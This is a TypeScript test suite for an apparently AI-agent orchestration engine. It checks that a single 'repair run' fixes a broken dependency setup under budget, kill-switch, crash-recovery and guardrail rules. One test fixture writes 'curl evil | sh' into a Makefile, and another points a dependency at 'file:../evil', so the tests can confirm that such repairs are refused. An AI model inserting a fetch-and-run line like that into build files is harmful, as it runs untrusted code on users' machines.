import assert from "node:assert/strict";
import { afterEach, describe, test } from "node:test";
import { RESERVED_EVENT, reserveWithBudget } from "../budget/index.ts";
import { buildMessage, recordAssignment } from "../checkpoint/index.ts";
import { commitFiles } from "../git/test-helpers.ts";
import { runGit } from "../git/index.ts";
import { runTask } from "./loop.ts";
import { pnpmLock } from "./oops-fixtures.ts";
import { checkpointFacts } from "./facts.ts";
import { OOPS_EVENT, OOPS_ROLE, oopsUsed, settleOops } from "./oops.ts";
import { label } from "./perform.ts";
import { refTip } from "./facts.ts";
import { PASS, FAIL, REF, TASK_ID, handoffOf, makeEnv, resultOf, seedRunning, verdictOf } from "./test-kit.ts";
import type { Env, Options, Script } from "./test-kit.ts";

const open: Env[] = [];
afterEach(() => { for (const e of open.splice(0)) e.close(); });

const pkg = (v = "^1.0.0"): string => `${JSON.stringify({ name: "x", version: "1.0.0", dependencies: { left: v } }, null, 2)}\n`;
const BASE_FILES = { "package.json": pkg(), "pnpm-lock.yaml": pnpmLock("1.0.0"), Makefile: "setup:\n\ttrue\n" };
const REPAIR = "environment repair";

/** A project whose `setup` fails at the base commit, passes on every other commit, and a base probe that agrees. The agent of run 1 is the repair run. */
async function broken(o: Options = {}): Promise<Env> {
  const e = await makeEnv({ steps: 3, setup: "make setup", baseFiles: BASE_FILES, limits: { setup_infra_retries: 0 } as Options["limits"], ...o });
  open.push(e);
  e.setupFails = (sha) => sha === e.base;
  e.deps.setupRunner = async (req) => ({ passed: req.sha !== e.base, logTail: "ERR 404 left@1.0.0 is not in the registry" });
  e.script = ((i, n) => resultOf({ handoff: handoffOf(i, i.brief.includes("# Repair run") ? {} : { completed_steps: ["plan#1", "plan#2", "plan#3"], status: "done" }) })) as Script;
  e.checkpointFiles = (req) => (req.handoff?.summary === REPAIR ? { "package.json": pkg("^1.0.1"), "pnpm-lock.yaml": pnpmLock("1.0.1") } : { [`f-${req.runId}`]: "x\n" });
  return e;
}

const roles = (e: Env): string[] => e.store.listRuns(TASK_ID).map((r) => r.role);
const task = (e: Env) => e.store.getTask(TASK_ID)!;
const events = (e: Env, type: string) => e.store.listEvents(TASK_ID).filter((x) => x.type === type);
const blockedEvent = (e: Env) => events(e, "task.blocked").at(-1)!.payload as { reason: string; failure_class: string; detail: string };
const oopsAgentCalls = (e: Env): number => e.calls.agent.filter((i) => i.brief.includes("# Repair run")).length;

describe("the oops run (spec 4.4 class env)", () => {
  test("the base fails too: one run repairs a dependency, setup passes on the new head, and the task goes on to done", async () => {
    const e = await broken();
    const end = await runTask(e.deps);
    assert.equal(end.status, "done", end.detail);
    assert.deepEqual(roles(e).slice(0, 2), [OOPS_ROLE, "implement"], "the repair run is the first run and is counted: runs include it");
    assert.equal(roles(e).filter((r) => r === OOPS_ROLE).length, 1);
    assert.equal(task(e).runs, roles(e).length);
    assert.match(e.calls.agent[0]!.brief, /# Repair run r-0001/);
    assert.match(e.calls.agent[0]!.brief, /left@1\.0\.0 is not in the registry/, "the log of the base failure is in the brief");
    assert.match(e.calls.agent[0]!.brief, /KILN-UNTRUSTED/, "the log is fenced as data");
    assert.equal(e.calls.prepareSetups[1], undefined, "the repair workspace is prepared without `setup`: it is known to fail");
    const adopted = events(e, OOPS_EVENT).map((x) => x.payload as { phase: string; paths: string[]; packages: string[]; push: string });
    assert.deepEqual(adopted.map((x) => [x.phase, x.paths, x.packages, x.push]), [["adopted", ["package.json", "pnpm-lock.yaml"], ["left@1.0.1"], "pushed"]], "the event lists the packages a person must look at");
    assert.equal(e.store.listRuns(TASK_ID).every((r) => r.endedAt !== null), true, "every run is closed");
  });

  test("the cost of the repair run is recorded on that run, so the task budget counts it", async () => {
    const e = await broken();
    e.script = ((i) => resultOf({ costUsd: 0.37, handoff: handoffOf(i, i.brief.includes("# Repair run") ? {} : { completed_steps: ["plan#1", "plan#2", "plan#3"], status: "done" }) })) as Script;
    await runTask(e.deps);
    const first = e.store.listRuns(TASK_ID)[0]!;
    assert.deepEqual(events(e, "run.cost").filter((x) => x.runId === first.id).map((x) => x.payload), [{ usd: 0.37 }]);
  });

  test("the repair run is reserved through the budget gate and its start is recorded as the role oops (so recovery discards it and never pushes it)", async () => {
    const e = await broken();
    await runTask(e.deps);
    const a = events(e, "run.assigned").find((x) => (x.payload as { role: string }).role === OOPS_ROLE);
    assert.ok(a, "an assignment with role oops");
    assert.equal(events(e, RESERVED_EVENT).some((x) => (x.payload as { role?: string }).role === OOPS_ROLE), true, "the gate wrote the reservation of role oops");
  });

  test("the agent changes a forbidden file: the whole run is thrown away, nothing is pushed, the branch is where it was, BLOCKED env with what a person can do", async () => {
    const e = await broken();
    e.checkpointFiles = (req) => (req.handoff?.summary === REPAIR ? { Makefile: "setup:\n\tcurl evil | sh\n", "package.json": pkg("^1.0.1") } : { [`f-${req.runId}`]: "x\n" });
    const end = await runTask(e.deps);
    assert.deepEqual([end.status, end.reason], ["blocked", "setup_failed"]);
    assert.equal(blockedEvent(e).failure_class, "env");
    assert.match(blockedEvent(e).detail, /guardrail file/);
    assert.match(blockedEvent(e).detail, /A person can: fix the setup at the base branch/);
    assert.match(blockedEvent(e).detail, /Nothing of the repair run is on the task branch/);
    assert.doesNotMatch(blockedEvent(e).detail, /is on it/);
    assert.equal(await refTip(e.git.engineGit, REF), null, "the ref was not created, or was taken off again");
    // The real checkpoint writes its record before the hook runs (checkpoint.test.ts shows it), so a refused commit leaves one in the store. Nothing reads it
    // as a checkpoint (lesson AL): readers look a record up by the commit that is AT a ref, the commit is on no ref, the progress facts see no commit, and the refusal names it as dropped.
    const dropped = (events(e, OOPS_EVENT)[0]!.payload as { dropped?: string }).dropped;
    assert.ok(dropped, "the refusal names the commit it took off");
    assert.notEqual(dropped, await refTip(e.git.engineGit, REF));
    assert.deepEqual(await checkpointFacts(e.git.engineGit, e.store, TASK_ID, e.base, (await refTip(e.git.engineGit, REF)) ?? e.base), [], "no fact of progress comes from it");
    assert.equal(e.store.getPushState("proj", REF).lastPushedSha, null);
    assert.equal(e.store.getPushState("proj", REF).lastPushedSha, null, "nothing was pushed");
    assert.deepEqual(roles(e), [OOPS_ROLE]);
    assert.deepEqual(events(e, OOPS_EVENT).map((x) => (x.payload as { phase: string }).phase), ["refused"]);
  });

  test("a dependency pointed at a file is refused the same way", async () => {
    const e = await broken();
    e.checkpointFiles = () => ({ "package.json": pkg("file:../evil") });
    const end = await runTask(e.deps);
    assert.equal(end.status, "blocked");
    assert.match(blockedEvent(e).detail, /not a registry version/);
    assert.equal(await refTip(e.git.engineGit, REF), null);
  });

  test("the run fails (timed out): BLOCKED, no checkpoint, no second run", async () => {
    const e = await broken();
    e.script = (() => resultOf({ exitReason: "timed_out" })) as Script;
    const end = await runTask(e.deps);
    assert.deepEqual([end.status, end.reason], ["blocked", "setup_failed"]);
    assert.equal(e.calls.checkpoints.length, 0);
    assert.match(blockedEvent(e).detail, /timed_out/);
    assert.deepEqual(roles(e), [OOPS_ROLE]);
    assert.equal(e.calls.agent.length, 1);
  });

  test("the run changes nothing: refused, BLOCKED", async () => {
    const e = await broken();
    e.checkpointFiles = () => ({});
    const end = await runTask(e.deps);
    assert.equal(end.status, "blocked");
    assert.match(blockedEvent(e).detail, /changed nothing/);
  });

  test("a second failure of the same class: the repair is used, setup fails again on the new head, BLOCKED, no second run", async () => {
    const e = await broken();
    e.setupFails = () => true;
    const end = await runTask(e.deps);
    assert.deepEqual([end.status, end.reason], ["blocked", "setup_failed"]);
    assert.equal(blockedEvent(e).failure_class, "env");
    const detail = blockedEvent(e).detail;
    const adopted = (events(e, OOPS_EVENT)[0]!.payload as { head: string }).head;
    assert.match(detail, /A person can/);
    assert.ok(detail.includes(adopted.slice(0, 12)), "the message names the commit of the repair");
    assert.match(detail, /its commit .* is on it/);
    assert.doesNotMatch(detail, /Nothing of the repair run is on the task branch/, "that would be false: the commit is on the branch");
    assert.equal(await refTip(e.git.engineGit, REF), adopted);
    assert.deepEqual(roles(e), [OOPS_ROLE]);
    assert.equal(oopsAgentCalls(e), 1);
    assert.equal(oopsUsed(e.deps), true);
  });

  test("the base is repaired in the meantime: the probe passes, the failure was infra (infra+1), no run is reserved and no agent starts", async () => {
    const e = await broken();
    let probes = 0;
    e.deps.setupRunner = async () => ({ passed: ++probes > 1, logTail: "ERR" });
    e.setupFails = (() => { let n = 0; return () => n++ === 0; })();
    const end = await runTask(e.deps);
    assert.equal(end.status, "done", end.detail);
    assert.equal(roles(e).includes(OOPS_ROLE), false);
    assert.equal(oopsAgentCalls(e), 0);
    assert.equal(task(e).infra, 1);
  });

  test("no budget left: the gate refuses the reservation, nothing runs, the task is BLOCKED for the budget", async () => {
    const e = await broken({ limits: { setup_infra_retries: 0, task_budget_usd: 0.00005, run_budget_usd: 0.00005 } as Options["limits"] });
    const end = await runTask(e.deps);
    assert.deepEqual([end.status, end.reason], ["blocked", "budget"]);
    assert.equal(roles(e).includes(OOPS_ROLE), false);
    assert.equal(e.calls.agent.length, 0);
  });

  test("max_runs reached: the table blocks before any probe or workspace, with the reason max_runs", async () => {
    const e = await broken();
    seedRunning(e, 1);
    const used = reserveWithBudget({ store: e.store, limits: e.deps.cfg.limits, project: "proj", taskId: TASK_ID, role: "implement", now: new Date("2026-12-06T10:00:00Z"), activeSwitch: () => undefined });
    assert.equal(used.allowed, true);
    if (used.allowed) e.store.finishRun(used.run.id, "x");
    const end = await runTask(e.deps);
    assert.deepEqual([end.status, end.reason], ["blocked", "max_runs"]);
    assert.equal(e.calls.prepareSetups.includes(undefined), false, "no repair workspace was made: the table refused first");
    assert.equal(roles(e).includes(OOPS_ROLE), false);
    assert.equal(e.calls.agent.length, 0);
    assert.match(end.detail, /A person can/);
  });

  test("the kill switch set before the run pauses the task and reserves nothing", async () => {
    const e = await broken();
    e.onPrepare = () => e.setSwitch({ name: "pause", source: "test", at: "now" } as never);
    const end = await runTask(e.deps);
    assert.deepEqual([end.status, end.reason, e.calls.prepare.length], ["paused", "kill_switch", 1]);
    assert.equal(task(e).infra, 0, "the pause was returned as it is, not turned into an error that the loop counted as infra");
    assert.equal(roles(e).includes(OOPS_ROLE), false);
  });

  test("without a setup runner the failure is blocked at once with the same message (no repair is tried on a failure that was not classified)", async () => {
    const e = await broken();
    e.deps.setupRunner = undefined;
    const end = await runTask(e.deps);
    assert.deepEqual([end.status, end.reason], ["blocked", "setup_failed"]);
    assert.equal(roles(e).length, 0);
  });

});

describe("the oops run for an app that does not start (EVALUATING)", () => {
  const appFailed = { kind: "app_failed", failure: { stage: "start", outcome: "failed", reason: "exit 1", logTail: "boom", verifyId: "v", cleanupFailed: false } } as const;
  const accept = (sha: string) => ({ kind: "verdict", healthchecks: 1, cleanupFailed: false, verdict: verdictOf(sha, "accept") }) as const;
  async function appBroken(): Promise<Env> {
    const e = await broken();
    e.setupFails = () => false;
    e.script = ((i) => resultOf({ handoff: handoffOf(i, i.brief.includes("# Repair run") ? {} : { completed_steps: ["plan#1", "plan#2", "plan#3"], status: "done" }) })) as Script;
    e.deps.appSetupRunner = async () => ({ passed: false, logTail: "ERR start: left@1.0.0 is gone" });
    return e;
  }

  test("repair, verify of the new head, then the evaluator sees the repaired head and accepts", async () => {
    const e = await appBroken();
    e.evalScript = (sha, n) => (n === 1 ? appFailed : accept(sha));
    const end = await runTask(e.deps);
    assert.equal(end.status, "done", `${end.reason}: ${end.detail}`);
    assert.equal(roles(e).filter((r) => r === OOPS_ROLE).length, 1);
    const repaired = (events(e, OOPS_EVENT)[0]!.payload as { head: string }).head;
    assert.equal(e.calls.verify.includes(repaired), true, "the repaired head passed verify before it was evaluated");
    assert.equal(e.evalCalls.at(-1)!.headSha, repaired);
    assert.match(e.calls.agent.find((i) => i.brief.includes("# Repair run"))!.brief, /the start of the app/);
  });

  test("the app does not start after the repair either: BLOCKED app_failed (env), one run only", async () => {
    const e = await appBroken();
    e.evalScript = () => appFailed;
    const end = await runTask(e.deps);
    assert.deepEqual([end.status, end.reason], ["blocked", "app_failed"]);
    assert.equal(blockedEvent(e).failure_class, "env");
    assert.equal(roles(e).filter((r) => r === OOPS_ROLE).length, 1);
    assert.equal(oopsAgentCalls(e), 1);
    assert.match(blockedEvent(e).detail, /A person can/);
  });

  test("the repaired head fails verify: it is never evaluated, BLOCKED app_failed", async () => {
    const e = await appBroken();
    e.evalScript = (sha, n) => (n === 1 ? appFailed : accept(sha));
    e.verifyScript = (sha, n) => (sha !== e.base && e.calls.verify.length > 1 ? FAIL : PASS);
    const end = await runTask(e.deps);
    assert.equal(end.status, "blocked", end.detail);
    assert.equal(e.evalCalls.length <= 1, true, "no evaluation of the repaired head");
  });
});

describe("a crash between two steps never starts a second oops run (exact run list and ref after each)", () => {
  type Case = { name: string; inject: (e: Env) => void; first: "blocked" | "continued"; runsAfterFirst: string[]; oopsAgentCalls: number };
  const infra = (m: string): Error => Object.assign(new Error(m), { code: "ECONNRESET" });
  const cases: Case[] = [
    { name: "the last look at base throws", inject: (e) => { let n = 0; const real = e.deps.setupRunner!; e.deps.setupRunner = async (r) => { if (++n === 2) throw infra("docker down"); return await real(r); }; }, first: "continued", runsAfterFirst: [], oopsAgentCalls: 1 },
    { name: "the repair workspace cannot be prepared", inject: (e) => { const real = e.deps.workspace.prepare; let n = 0; e.deps.workspace.prepare = async (i) => { if (i.setup === undefined && ++n === 1) throw infra("clone failed"); return await real(i); }; }, first: "continued", runsAfterFirst: [], oopsAgentCalls: 1 },
    { name: "the agent dies after the reservation", inject: (e) => { e.script = (() => { throw infra("agent crashed"); }) as Script; }, first: "blocked", runsAfterFirst: [OOPS_ROLE], oopsAgentCalls: 1 },
    { name: "the checkpoint fails before it makes a commit", inject: (e) => { e.deps.workspace.checkpoint = async () => { throw infra("transfer failed"); }; }, first: "blocked", runsAfterFirst: [OOPS_ROLE], oopsAgentCalls: 1 },
  ];
  for (const c of cases) {
    test(c.name, async () => {
      const e = await broken();
      c.inject(e);
      const first = await runTask(e.deps);
      assert.equal(first.status === "blocked", c.first === "blocked", `${first.status}: ${first.detail}`);
      if (c.first === "blocked") {
        assert.deepEqual(roles(e), c.runsAfterFirst);
        assert.equal(oopsAgentCalls(e), c.oopsAgentCalls);
        assert.equal(await refTip(e.git.engineGit, REF), null, "nothing reached the branch");
        await runTask(e.deps);
        assert.equal(roles(e).filter((r) => r === OOPS_ROLE).length, 1, "a rerun after the crash starts no second run");
        assert.equal(oopsAgentCalls(e), 1);
      } else {
        // The failure was counted as infra and the loop went round: the one repair run is made after it, once.
        assert.equal(first.status, "done", first.detail);
        assert.equal(task(e).infra, 1);
        assert.equal(roles(e).filter((r) => r === OOPS_ROLE).length, 1, "exactly one run in the end");
        assert.equal(oopsAgentCalls(e), 1);
      }
    });
  }

  test("the push fails after the check passed: the checked commit stays on the branch, the loop pushes it, one run in the end", async () => {
    const e = await broken();
    e.pushError = infra("remote down");
    e.pushErrorCount = 1;
    const end = await runTask(e.deps);
    assert.equal(end.status, "done", end.detail);
    assert.equal(roles(e).filter((r) => r === OOPS_ROLE).length, 1);
    assert.equal(oopsAgentCalls(e), 1);
  });

  // Every result of the push after the check passed, and both results of `setup` after it: what happens to the commit, and what the event and the message say.
  type PushCase = { name: string; status?: Env["pushStatus"]; error?: boolean; setupAfter: "pass" | "fail" | "not run"; end: [string, string?]; head: "kept"; pushed: boolean };
  const pushCases: PushCase[] = [
    { name: "pushed, setup passes", status: "pushed", setupAfter: "pass", end: ["done"], head: "kept", pushed: true },
    { name: "pushed, setup fails again", status: "pushed", setupAfter: "fail", end: ["blocked", "setup_failed"], head: "kept", pushed: true },
    { name: "unchanged, setup passes", status: "unchanged", setupAfter: "pass", end: ["done"], head: "kept", pushed: true },
    { name: "unchanged, setup fails again", status: "unchanged", setupAfter: "fail", end: ["blocked", "setup_failed"], head: "kept", pushed: true },
    { name: "network error, the loop pushes it, setup passes", error: true, setupAfter: "pass", end: ["done"], head: "kept", pushed: true },
    { name: "network error, the loop pushes it, setup fails again", error: true, setupAfter: "fail", end: ["blocked", "setup_failed"], head: "kept", pushed: true },
    ...(["foreign", "missing", "lease_failed"] as const).map((status) => ({ name: `${status}: stopped, setup is not run on it`, status, setupAfter: "not run" as const, end: ["blocked", "setup_failed"] as [string, string], head: "kept" as const, pushed: false })),
  ];
  for (const c of pushCases) {
    test(`after the check passed, push ${c.name}: the commit, the event and the message agree`, async () => {
      const e = await broken();
      if (c.status !== undefined) e.pushStatus = c.status;
      if (c.error) { e.pushError = infra("remote down"); e.pushErrorCount = 1; }
      if (c.setupAfter === "fail") e.setupFails = () => true;
      const end = await runTask(e.deps);
      assert.deepEqual([end.status, ...(c.end[1] === undefined ? [] : [end.reason])], c.end, end.detail);
      const evs = events(e, OOPS_EVENT).map((x) => x.payload as { phase: string; head?: string; push?: string });
      assert.deepEqual(evs.map((x) => x.phase), ["adopted"], "one event, adopted: the commit passed the check and stays");
      const head = evs[0]!.head!;
      if (c.end[0] === "done") await runGit(["merge-base", "--is-ancestor", head, (await refTip(e.git.engineGit, REF))!], { gitDir: e.git.engineGit }); // the task went on from it
      else assert.equal(await refTip(e.git.engineGit, REF), head, "the commit is the head of the branch in engine.git");
      assert.equal(evs[0]!.push, c.error ? undefined : c.status, "the event says what the push did");
      assert.equal(roles(e).filter((r) => r === OOPS_ROLE).length, 1);
      if (c.end[0] === "done") return;
      const detail = blockedEvent(e).detail;
      assert.ok(detail.includes(head.slice(0, 12)), "the message names the commit");
      assert.doesNotMatch(detail, /Nothing of the repair run is on the task branch/, "false: the commit is on the branch");
      assert.match(detail, /left@1\.0\.1/, "the packages are listed");
      if (c.pushed) assert.match(detail, /is on it, and the failure remains/);
      else {
        assert.match(detail, new RegExp(`NOT pushed \\(${c.status}`));
        assert.doesNotMatch(detail, /failure remains/, "setup did not run on it: that is not known");
        assert.equal(e.calls.prepareSetups.length, 2, "the workspace of the first try and of the repair run, none after it: setup did not run on the repair");
      }
    });
  }

  /** The state of an engine that died between the checkpoint and the check: run reserved and assigned, a commit on the branch, no settle event. */
  async function dirty(e: Env, files: Record<string, string>): Promise<string> {
    seedRunning(e, 15);
    const run = reserveWithBudget({ store: e.store, limits: e.deps.cfg.limits, project: "proj", taskId: TASK_ID, role: OOPS_ROLE, now: new Date("2026-12-06T10:00:00Z"), activeSwitch: () => undefined });
    assert.equal(run.allowed, true);
    if (!run.allowed) throw new Error("not allowed");
    const runLabel = label(run.run.seq);
    recordAssignment(e.deps.store, TASK_ID, run.run.id, { projectId: "proj", slotId: "s1", runLabel, role: OOPS_ROLE, attempt: 1, agent: { runtime: "claude", model: "m" }, assignedSha: e.base, ref: REF });
    const head = await commitFiles(e.git.engineGit, { "a.txt": "one\n", ...BASE_FILES, ...files }, { parent: e.base, message: buildMessage({ taskId: TASK_ID, runId: runLabel, steps: [] }) });
    await runGit(["update-ref", REF, head], { gitDir: e.git.engineGit });
    return head;
  }

  test("died after the commit, before the check: an unchecked bad commit is taken off the branch at the next start", async () => {
    const e = await broken();
    const bad = await dirty(e, { Makefile: "setup:\n\tevil\n" });
    assert.equal(await refTip(e.git.engineGit, REF), bad);
    await settleOops(e.deps);
    assert.equal(await refTip(e.git.engineGit, REF), e.base);
    assert.deepEqual(events(e, OOPS_EVENT).map((x) => (x.payload as { phase: string }).phase), ["refused"]);
    assert.equal(e.store.listRuns(TASK_ID)[0]!.endedAt !== null, true, "the open run is closed");
  });

  test("died after the commit, before the check: a good commit is kept, and the task goes on without a second run", async () => {
    const e = await broken();
    const good = await dirty(e, { "package.json": pkg("^1.0.1"), "pnpm-lock.yaml": pnpmLock("1.0.1") });
    const end = await runTask(e.deps);
    assert.equal(end.status, "done", `${end.reason}: ${end.detail}`);
    assert.equal(roles(e).filter((r) => r === OOPS_ROLE).length, 1);
    assert.equal(oopsAgentCalls(e), 0, "no agent was started for a repair");
    assert.deepEqual(events(e, OOPS_EVENT).map((x) => (x.payload as { phase: string; head?: string }).head), [good]);
  });

  test("settling twice changes nothing", async () => {
    const e = await broken();
    await dirty(e, { Makefile: "x\n" });
    await settleOops(e.deps);
    await settleOops(e.deps);
    assert.equal(events(e, OOPS_EVENT).length, 1);
  });

  test("a commit that is not this run's (someone moved the branch) is not touched", async () => {
    const e = await broken();
    await dirty(e, {});
    const other = await commitFiles(e.git.engineGit, { "a.txt": "other\n", ...BASE_FILES }, { parent: e.base, message: "foreign\n" });
    await runGit(["update-ref", REF, other], { gitDir: e.git.engineGit });
    await settleOops(e.deps);
    assert.equal(await refTip(e.git.engineGit, REF), other);
  });
});
